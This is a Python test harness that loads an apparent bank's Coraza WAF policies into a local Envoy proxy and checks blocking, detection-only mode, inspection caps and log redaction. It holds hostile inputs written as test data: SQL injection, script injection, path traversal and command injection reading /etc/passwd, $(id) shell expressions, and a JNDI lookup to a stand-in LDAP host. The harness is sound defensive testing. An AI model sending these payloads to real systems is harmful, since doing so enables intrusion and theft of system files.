#!/usr/bin/env python3
# SPDX-License-Identifier: Apache-2.0
# Copyright (c) OpenBank contributors. Licensed under the Apache License, Version 2.0.
"""Run the edge WAF policies from gitops in the real proxy and check what they do.

A bad SecLang directive passes the Kubernetes API and `kubectl` shows the policy Accepted; only
Envoy compiles it. So this loads every Coraza EnvoyExtensionPolicy found under gitops/components,
unchanged, into the same Envoy and Composer images the cluster runs, and asserts:

  - a blocking policy refuses attacks and passes normal requests;
  - a detection-only policy records the same attacks and never changes a response;
  - the inspection caps hold: the most expensive input stays under BUDGET_MS;
  - the access log carries rule IDs but no request value, and every proxy log line that does
    carry one matches the drop stage in apps/alloy.yaml;
  - a listener with the WAF engine off passes the attacks (negative control: the refusals
    above come from the WAF and not from the harness).

Usage: run.py [--module libcomposer.so]    Needs docker, PyYAML. Takes under a minute.
"""
import argparse, glob, http.client, json, pathlib, re, socket, subprocess, sys, tempfile, time, uuid
import yaml

ROOT = pathlib.Path(__file__).resolve().parents[3]
GITOPS = ROOT / "openbank-infra/gitops"
# Envoy Gateway picks the proxy image, so no manifest names it. When the chart moves, read the
# new default off a running proxy pod and update both lines.
CHART = "v1.9.5"
ENVOY = "envoyproxy/envoy:distroless-v1.39.6@sha256:1cac8b3a2f72d5a0918f54d7b49e68aae0b0ba325c2d50c8a9a3fff7a4d1f994"
BUDGET_MS = 250  # median; normal results are below 50, so this fails on a lost cap, not on a slow runner
CANARY = "CANARY7f3a"

FAILED = []


def check(ok, what):
    print(("ok    " if ok else "FAIL  ") + what)
    if not ok:
        FAILED.append(what)


def docker(*a, ok=True):
    r = subprocess.run(["docker", *a], capture_output=True, text=True)
    if ok and r.returncode:
        sys.exit(f"docker {a[0]} failed: {r.stderr.strip()[-800:]}")
    return r


def policies():
    out = []
    for f in sorted(glob.glob(str(GITOPS / "components/**/*.yaml"), recursive=True)):
        text = pathlib.Path(f).read_text()
        if "kind: EnvoyExtensionPolicy" not in text:
            continue
        for d in yaml.safe_load_all(text):
            if d and d.get("kind") == "EnvoyExtensionPolicy":
                for m in d["spec"].get("dynamicModule", []):
                    if m.get("filterName") == "coraza-waf":
                        out.append((d["metadata"]["name"], m["config"]))
    return out


def engine(cfg):
    return [x.split()[1] for x in cfg["directives"] if x.startswith("SecRuleEngine")][-1]


def listener(port, name, cfg, fmt):
    waf = {"name": "waf", "typed_config": {
        "@type": "type.googleapis.com/envoy.extensions.filters.http.dynamic_modules.v3.DynamicModuleFilter",
        "dynamic_module_config": {"do_not_close": True, "module": {"local": {"filename": "/m/libcomposer.so"}}},
        "filter_name": "coraza-waf",
        "filter_config": {"@type": "type.googleapis.com/google.protobuf.StringValue", "value": json.dumps(cfg)}}}
    router = {"name": "envoy.filters.http.router", "typed_config": {
        "@type": "type.googleapis.com/envoy.extensions.filters.http.router.v3.Router"}}
    hcm = {"@type": "type.googleapis.com/envoy.extensions.filters.network.http_connection_manager.v3.HttpConnectionManager",
           "stat_prefix": name, "http_filters": [waf, router],
           "access_log": [{"name": "f", "typed_config": {
               "@type": "type.googleapis.com/envoy.extensions.access_loggers.file.v3.FileAccessLog",
               "path": "/dev/stdout", "log_format": {"json_format": fmt}}}],
           "route_config": {"virtual_hosts": [{"name": "v", "domains": ["*"], "routes": [{
               "name": name, "match": {"prefix": "/"},
               "direct_response": {"status": 200, "body": {"inline_string": "ok"}}}]}]}}
    return {"name": name, "address": {"socket_address": {"address": "0.0.0.0", "port_value": port}},
            "filter_chains": [{"filters": [{"name": "hcm", "typed_config": hcm}]}]}


H = {"host": "api.open-bank.tech", "user-agent": "openbank-app/1.0", "accept": "*/*"}
J = {**H, "content-type": "application/json"}
S = "%20"
LEGIT = {
    "plain GET": ("GET", "/api/v1/accounts?page=2&size=20", H, None),
    "docs page": ("GET", "/docs/getting-started/", {**H, "accept": "text/html"}, None),
    "GET with IBAN": ("GET", "/api/v1/accounts?iban=CZ6508000000192000145399", H, None),
    "GET with bearer token": ("GET", "/api/v1/me", {**H, "authorization": "Bearer " + "eyJhbGciOi" * 100}, None),
    "GET with session cookie": ("GET", "/", {**H, "cookie": "session=" + "aZ0-_" * 600}, None),
    "HEAD": ("HEAD", "/", H, None),
}
# Real requests the shared baseline once matched; each needs an exclusion in waf-baseline.yaml.
BASELINE_LEGIT = {
    "Next.js route chunk": ("GET", "/_next/static/chunks/app/parties/%5Bid%5D/page-a596f9b4b04ebb29.js", H, None),
    "Next.js route chunk, two levels": ("GET", "/_next/static/chunks/app/docs/release-notes/%5Bservice%5D/page-9d42fd1e692a43b3.js", H, None),
    "registry layer upload": ("PUT", "/v2/openbank/developer-memory/blobs/uploads/859223a4-3c3a-44aa-9d1f-5a2f1c0e7b11?digest=sha256%3Aabc",
                              {**H, "content-type": "application/octet-stream"}, "x"),
    "registry layer chunk": ("PATCH", "/v2/openbank/developer-memory/blobs/uploads/859223a4-3c3a-44aa-9d1f-5a2f1c0e7b11",
                             {**H, "content-type": "application/octet-stream"}, "x"),
}
# What the contract broker's clients send.
PACT_LEGIT = {
    "publish a contract": ("PUT", "/pacts/provider/ledger/consumer/transaction/version/1.2.3%2Bsha.abc123", J, json.dumps({"a": "x" * 20_000})),
    "record a verification": ("POST", "/pacts/provider/ledger/consumer/transaction/pact-version/ab12/verification-results", J, "{}"),
    "deploy check": ("GET", "/can-i-deploy?pacticipant=ledger&version=1.2.3&to=sandbox", {**H, "accept": "application/hal+json"}, None),
    "deploy matrix": ("GET", "/matrix?q[][pacticipant]=ledger&q[][version]=1.2.3&latestby=cvpv", {**H, "accept": "application/hal+json"}, None),
    "tag a version": ("PUT", "/pacticipants/ledger/versions/1.2.3/tags/main", J, "{}"),
}
# The exclusions must stay narrow: the same rules still match next to the excluded input.
BASELINE_ATTACK = {
    "shell expression in a chunk query": ("GET", f"/_next/static/x.js?c=$(id)&d={CANARY}", H, None),
    "shell expression in another path": ("GET", f"/app/$(id)/x?d={CANARY}", H, None),
    "unexpected content type outside uploads": ("PUT", f"/api/v1/x?c={CANARY}", {**H, "content-type": "application/octet-stream"}, "x"),
    "SQL injection in an upload path": ("PUT", f"/v2/a/blobs/uploads/1?id=1%27{S}UNION{S}SELECT{S}password{S}FROM{S}users--{CANARY}",
                                        {**H, "content-type": "application/octet-stream"}, "x"),
}
ATTACK = {
    "SQL injection": ("GET", f"/x?id=1%27{S}UNION{S}SELECT{S}password{S}FROM{S}users--{CANARY}", H, None),
    "cross-site scripting": ("GET", f"/x?q=%3Cscript%3Ealert(1)%3C/script%3E{CANARY}", H, None),
    "path traversal": ("GET", f"/x?f=../../../../etc/passwd&c={CANARY}", H, None),
    "command injection": ("GET", f"/x?c=;cat{S}/etc/passwd;{CANARY}", H, None),
    "JNDI lookup in a header": ("GET", "/x", {**H, "x-api": "${jndi:ldap://a.example/" + CANARY + "}"}, None),
}
BODY_ATTACK = {
    "SQL injection in JSON": ("POST", "/x", J, json.dumps({"q": f"1' UNION SELECT password FROM users--{CANARY}"})),
    "script in JSON": ("POST", "/x", J, json.dumps({"q": f"<script>alert(1)</script>{CANARY}"})),
}
# What a blocking policy answers to input over a cap. Anything not listed is within the caps.
OVER_CAP = {"1 MB body": 413, "700 JSON fields": 413, "30 KB URL": 414, "30 KB cookie": 431, "30 KB header": 431,
            "300 query arguments": 400, "300 form arguments": 400}
COST = {
    "1 MB body": ("POST", "/x", J, '{"a":"' + "x" * 1_000_000 + '"}'),
    "body at the cap": ("POST", "/x", J, '{"a":"' + "x" * 8000 + '"}'),
    "700 JSON fields": ("POST", "/x", J, json.dumps({f"k{i}": i for i in range(700)})),
    "30 KB URL": ("GET", "/x?q=" + "Ab3" * 10_000, H, None),
    "30 KB cookie": ("GET", "/x", {**H, "cookie": "a=" + "Ab3" * 10_000}, None),
    "30 KB header": ("GET", "/x", {**H, "x-a": "Ab3" * 10_000}, None),
    "300 query arguments": ("GET", "/x?" + "&".join(f"a{i}=1" for i in range(300)), H, None),
    "300 form arguments": ("POST", "/x", {**H, "content-type": "application/x-www-form-urlencoded"},
                           "&".join(f"a{i}=1" for i in range(300))),
}


SENT = [0]


def send(port, method, path, headers, body):
    SENT[0] += 1
    c = http.client.HTTPConnection("127.0.0.1", port, timeout=15)
    t = time.monotonic()
    try:
        try:
            c.request(method, path, body, headers)
        except (BrokenPipeError, ConnectionResetError):
            pass  # the proxy may answer before it has read a refused body
        code = c.getresponse().status
    except Exception as e:  # a dropped connection is a result here, not a harness error
        code = type(e).__name__
    finally:
        c.close()
    return code, (time.monotonic() - t) * 1000


def first_byte(port):
    """Send headers, hold the body back, then send its first byte. Returns (answered early, answered)."""
    SENT[0] += 1
    with socket.create_connection(("127.0.0.1", port), timeout=5) as c:
        c.sendall(b"POST /x HTTP/1.1\r\nhost: api.open-bank.tech\r\nuser-agent: a\r\naccept: */*\r\n"
                  b"content-type: application/json\r\ncontent-length: 2\r\n\r\n")
        c.settimeout(0.5)
        try:
            return True, c.recv(64).startswith(b"HTTP/1.1 200")
        except socket.timeout:
            pass
        c.settimeout(5)
        c.sendall(b"{")
        try:
            return False, c.recv(64).startswith(b"HTTP/1.1 200")
        except socket.timeout:
            return False, False


def stats(admin):
    c = http.client.HTTPConnection("127.0.0.1", admin, timeout=5)
    c.request("GET", "/stats/prometheus")
    return c.getresponse().read().decode()


def counters(admin):
    out = {}
    for line in stats(admin).splitlines():
        m = re.match(r'envoy_dynamicmodulescustom_waf_rule_matched\{(.*)\} (\d+)', line)
        if m:
            lab = dict(re.findall(r'(\w+)="([^"]*)"', m[1]))
            out.setdefault(lab["authority"], {})[lab["rule_id"]] = int(m[2])
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--module", help="libcomposer.so to use instead of the one in the pinned image")
    a = ap.parse_args()

    chart = yaml.safe_load((GITOPS / "apps/envoy-gateway.yaml").read_text())
    spec = chart["spec"]
    rev = [s["targetRevision"] for s in (spec.get("sources") or [spec["source"]]) if s.get("chart")][0]
    check(rev == CHART, f"ENVOY in this file is the default of the deployed chart ({rev})")

    pols = policies()
    if not any(engine(c) == "On" for _, c in pols):
        sys.exit("no blocking WAF policy found: the harness has nothing to test")
    control = json.loads(json.dumps(pols[0][1]))
    control["directives"] = ["SecRuleEngine Off" if x.startswith("SecRuleEngine") else x for x in control["directives"]]
    pols.append(("control-engine-off", control))

    docs = list(yaml.safe_load_all((GITOPS / "components/envoy-gateway/gateway.yaml").read_text()))
    proxy = [d for d in docs if d and d["kind"] == "EnvoyProxy"][0]["spec"]
    fmt = proxy["telemetry"]["accessLog"]["settings"][0]["format"]["json"]
    order = {"name": "envoy.filters.http.dynamic_modules", "after": "envoy.filters.http.local_ratelimit"}
    check(order in proxy.get("filterOrder", []), "gateway.yaml puts rate limiting before the WAF")
    dep = proxy["provider"]["kubernetes"]["envoyDeployment"]
    lim = dep["container"]["resources"]["limits"]
    env = [x for e in dep["container"]["env"] for x in ("-e", f"{e['name']}={e['value']}")]
    # The cluster pulls through a private cache; the digest makes the public copy the same bytes.
    ref = dep["pod"]["volumes"][0]["image"]["reference"].split("/ghcr/", 1)[1]
    composer = "ghcr.io/" + ref.split(":")[0] + "@" + ref.split("@")[1]

    tag = "edge-waf-" + uuid.uuid4().hex[:8]
    tmp = pathlib.Path(tempfile.mkdtemp())
    if a.module:
        module = pathlib.Path(a.module).resolve()
    else:
        module = tmp / "libcomposer.so"
        docker("create", "--name", tag + "-m", composer, "none")
        r = docker("cp", f"{tag}-m:/libcomposer.so", str(module), ok=False)
        docker("rm", tag + "-m")
        if r.returncode:
            sys.exit(r.stderr)
    boot = {"admin": {"address": {"socket_address": {"address": "0.0.0.0", "port_value": 19000}}},
            "static_resources": {"listeners": [listener(10000 + i, n, c, fmt) for i, (n, c) in enumerate(pols)]}}
    (tmp / "envoy.json").write_text(json.dumps(boot))
    tmp.chmod(0o755)
    ports = [x for p in [19000, *range(10000, 10000 + len(pols))] for x in ("-p", f"127.0.0.1::{p}")]
    mem = lim["memory"].replace("Mi", "m")
    try:
        docker("run", "-d", "--name", tag, "--memory", mem, "--cpus", str(lim["cpu"]), *env, *ports,
               "-v", f"{tmp}/envoy.json:/e.json:ro", "-v", f"{module}:/m/libcomposer.so:ro",
               ENVOY, "-c", "/e.json", "--concurrency", "2",
               "--file-flush-interval-msec", "200")
        run(tag, pols, pathlib.Path(GITOPS / "apps/alloy.yaml").read_text())
    finally:
        docker("rm", "-f", tag, ok=False)
    print(f"\n{len(FAILED)} failed")
    return 1 if FAILED else 0


def run(tag, pols, alloy):
    logs = lambda: (lambda r: r.stdout + r.stderr)(docker("logs", tag))
    for _ in range(60):
        if "starting main dispatch loop" in logs():
            break
        if docker("inspect", "-f", "{{.State.Running}}", tag).stdout.strip() != "true":
            why = [l for l in logs().splitlines() if "Failed to load configuration" in l]
            sys.exit("Envoy refused the configuration:\n" + "\n".join(why or logs().splitlines()[-5:]))
        time.sleep(0.5)
    else:
        sys.exit("Envoy did not start")
    host = lambda p: int(docker("port", tag, str(p)).stdout.split()[0].rsplit(":", 1)[1])
    admin = host(19000)
    port = {n: host(10000 + i) for i, (n, _) in enumerate(pols)}

    # EdgeWafNotLoaded reads this series, so it has to exist on a proxy that has served nothing.
    check("envoy_dynamicmodulescustom_waf_tx_total" in stats(admin), "the WAF counter exists before the first request")

    for name, cfg in pols:
        mode = engine(cfg)
        body = "SecRequestBodyAccess On" in cfg["directives"]
        baseline = name == "edge-waf-baseline"
        attacks = {**ATTACK, **(BODY_ATTACK if body else {}), **(BASELINE_ATTACK if baseline else {})}
        for k, r in {**LEGIT, **(BASELINE_LEGIT if baseline else {}), **(PACT_LEGIT if name == "pact-broker-waf" else {})}.items():
            code, _ = send(port[name], *r)
            check(code == 200, f"{name}: {k} passes ({code})")
        after_legit = sum(v for i, v in counters(admin).get(name, {}).items() if i in ("949110", "949111"))
        check(after_legit == 0, f"{name}: no legitimate request reaches the anomaly threshold")
        for k, r in attacks.items():
            code, _ = send(port[name], *r)
            want = 403 if mode == "On" else 200
            check(code == want, f"{name}: {k} answers {want} ({code})")
        n = len(attacks)
        got = counters(admin).get(name, {})
        # In detection a match in phase 1 raises both threshold rules, so count the final one only.
        scored = got.get("949110", 0) + (got.get("949111", 0) if mode == "On" else 0)
        check(scored == (0 if mode == "Off" else n), f"{name}: {scored} of {n} attacks recorded over the threshold, engine {mode}")
        if mode == "Off":
            continue
        if not body:
            early, answered = first_byte(port[name])
            check(answered, f"{name}: a streaming request goes through at its first body byte (headers alone: {'sent' if early else 'held'})")
        for k, r in COST.items():
            res = [send(port[name], *r) for _ in range(5)]
            ms = sorted(t for _, t in res)[2]
            codes = {c for c, _ in res}
            check(ms < BUDGET_MS, f"{name}: {k} costs {ms:.0f} ms, budget {BUDGET_MS}")
            # A policy cannot refuse input it does not read: a body, or a cookie its header cap leaves out.
            unread = (r[3] is not None and not body) or ("cookie" in r[2] and any("!REQUEST_HEADERS:Cookie" in d for d in cfg["directives"]))
            refused = mode == "On" and not unread
            want = OVER_CAP.get(k, 200) if refused else 200
            check(codes == {want}, f"{name}: {k} answers {want} ({codes})")
        got = counters(admin).get(name, {})
        check(got.get("10010", 0) and got.get("10011", 0), f"{name}: oversized URL and header are recorded")

    time.sleep(1)
    lines = logs().splitlines()
    access = [l for l in lines if l.startswith("{") and '"response_code"' in l]
    check(len(access) == SENT[0], f"every request has an access-log line ({len(access)} of {SENT[0]})")
    ids = [l for l in access if re.search(r'"waf_rules":"[\d,]*942100', l)]
    check(bool(ids), "the access log names the matched rule IDs")
    check(not [l for l in access if CANARY in l], f"no access-log line carries a request value ({len(access)} lines)")
    sel = re.search(r"selector\s*=\s*`([^`]*coraza[^`]*)`", alloy)
    if not sel:
        check(False, "apps/alloy.yaml has a drop stage for WAF match lines")
        return
    needles = [json.loads('"' + x + '"') for x in re.findall(r'\|=\s*"((?:[^"\\]|\\.)*)"', sel[1])]
    leaks = [l for l in lines if CANARY in l]
    check(bool(leaks), f"the proxy log does carry request values, so the next check is not vacuous ({len(leaks)} lines)")
    kept = [l for l in leaks if not all(x in l for x in needles)]
    check(not kept, f"apps/alloy.yaml drops every such line {('kept: ' + kept[0][:300]) if kept else ''}")
    check(not [l for l in access if all(x in l for x in needles)], "apps/alloy.yaml keeps every access-log line")
    st = docker("inspect", "-f", "{{.State.Running}} {{.State.OOMKilled}}", tag).stdout.split()
    check(st == ["true", "false"], f"the proxy survived within the production limits {st}")


if __name__ == "__main__":
    sys.exit(main())
